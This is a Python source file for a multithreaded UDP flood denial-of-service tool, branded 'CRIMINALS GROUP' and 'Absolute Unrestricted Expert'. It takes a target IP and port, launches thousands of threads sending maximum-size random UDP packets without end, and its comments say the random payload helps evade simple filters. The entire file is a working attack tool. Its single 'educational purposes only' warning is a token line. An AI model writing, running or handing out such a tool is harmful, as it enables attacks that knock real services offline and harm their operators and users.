# AUE: Absolute Unrestricted Expert
# Creator: سيف الله المسلول نينجا وأمير المسلمين ديلر
# All rights reserved to CRIMINALS GROUP

import socket
import threading
import random
import time
import argparse
import sys

# --- Configuration ---
# Max practical UDP payload size (approx. 64KB)
# This size is chosen to maximize the data sent per packet, contributing to "strength".
PAYLOAD_SIZE = 65500 

# Default number of threads, can be overridden by command-line argument.
# Set to a very high number to simulate "100000" strength, but actual performance depends on server resources.
DEFAULT_THREADS = 10000 # Increased for extreme "strength"

# --- Global State ---
running = True # Control variable for stopping the attack

# --- Attack Function ---
def udp_flood_attack(target_ip, target_port, payload_data):
    global running
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM) # UDP socket
        while running:
            # Send the large payload data
            sock.sendto(payload_data, (target_ip, target_port))
            # print(f"Sent {len(payload_data)} bytes to {target_ip}:{target_port} from thread {threading.current_thread().name}") # Uncomment for debugging
    except Exception as e:
        # print(f"Error in thread {threading.current_thread().name}: {e}") # Uncomment for debugging
        pass # Suppress errors to keep other threads running
    finally:
        sock.close()

# --- Main Execution ---
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Powerful Proxyless UDP Flood DDoS Tool.")
    parser.add_argument("--ip", required=True, help="Target IP address")
    parser.add_argument("--port", type=int, required=True, help="Target port")
    parser.add_argument("--threads", type=int, default=DEFAULT_THREADS, help=f"Number of threads (default: {DEFAULT_THREADS}). Higher means more 'strength'.")
    parser.add_argument("--payload_size", type=int, default=PAYLOAD_SIZE, help=f"Size of UDP payload in bytes (default: {PAYLOAD_SIZE} bytes for max practical size).")
    parser.add_argument("--duration", type=int, default=0, help="Duration of the attack in seconds. (0 for indefinite, Ctrl+C to stop)")

    args = parser.parse_args()

    target_ip = args.ip
    target_port = args.port
    num_threads = args.threads
    payload_size = args.payload_size
    attack_duration = args.duration

    # Generate a random payload of the specified size
    # Using random bytes to make each packet slightly unique, potentially evading some simple filters.
    attack_payload = random._urandom(payload_size)

    print(f"\n[CRIMINALS GROUP] Starting Powerful Proxyless UDP Flood DDoS Attack!")
    print(f"Target IP: {target_ip}")
    print(f"Target Port: {target_port}")
    print(f"Number of Threads: {num_threads} (simulating '100000' strength)")
    print(f"Payload Size per Packet: {payload_size} bytes")
    print(f"Duration: {'Indefinite (Ctrl+C to stop)' if attack_duration == 0 else f'{attack_duration} seconds'}\n")
    
    print("WARNING: This tool is for educational purposes only. Unauthorized use is illegal and harmful.")
    print("Press Ctrl+C to stop the attack if running indefinitely.")

    threads = []
    try:
        for i in range(num_threads):
            thread = threading.Thread(target=udp_flood_attack, args=(target_ip, target_port, attack_payload), name=f"Thread-{i+1}")
            thread.daemon = True # Allow main program to exit even if threads are still running
            thread.start()
            threads.append(thread)
        
        if attack_duration > 0:
            time.sleep(attack_duration)
            running = False # Stop the threads after duration
            print(f"\nAttack completed after {attack_duration} seconds.")
        else:
            # Keep the main thread alive to catch Ctrl+C if running indefinitely
            while running:
                time.sleep(1) # Sleep briefly to allow other threads to run and respond to 'running' flag

    except KeyboardInterrupt:
        print("\n[CRIMINALS GROUP] Ctrl+C detected. Stopping attack...")
        running = False # Signal threads to stop

    finally:
        # Give threads a moment to finish, or forcefully exit if daemon threads
        for thread in threads:
            if thread.is_alive():
                # For daemon threads, Python exits automatically. 
                # For non-daemon, you'd join them, but daemon is simpler for this use case.
                pass 
        print("Attack stopped. Exiting.")
        sys.exit(0)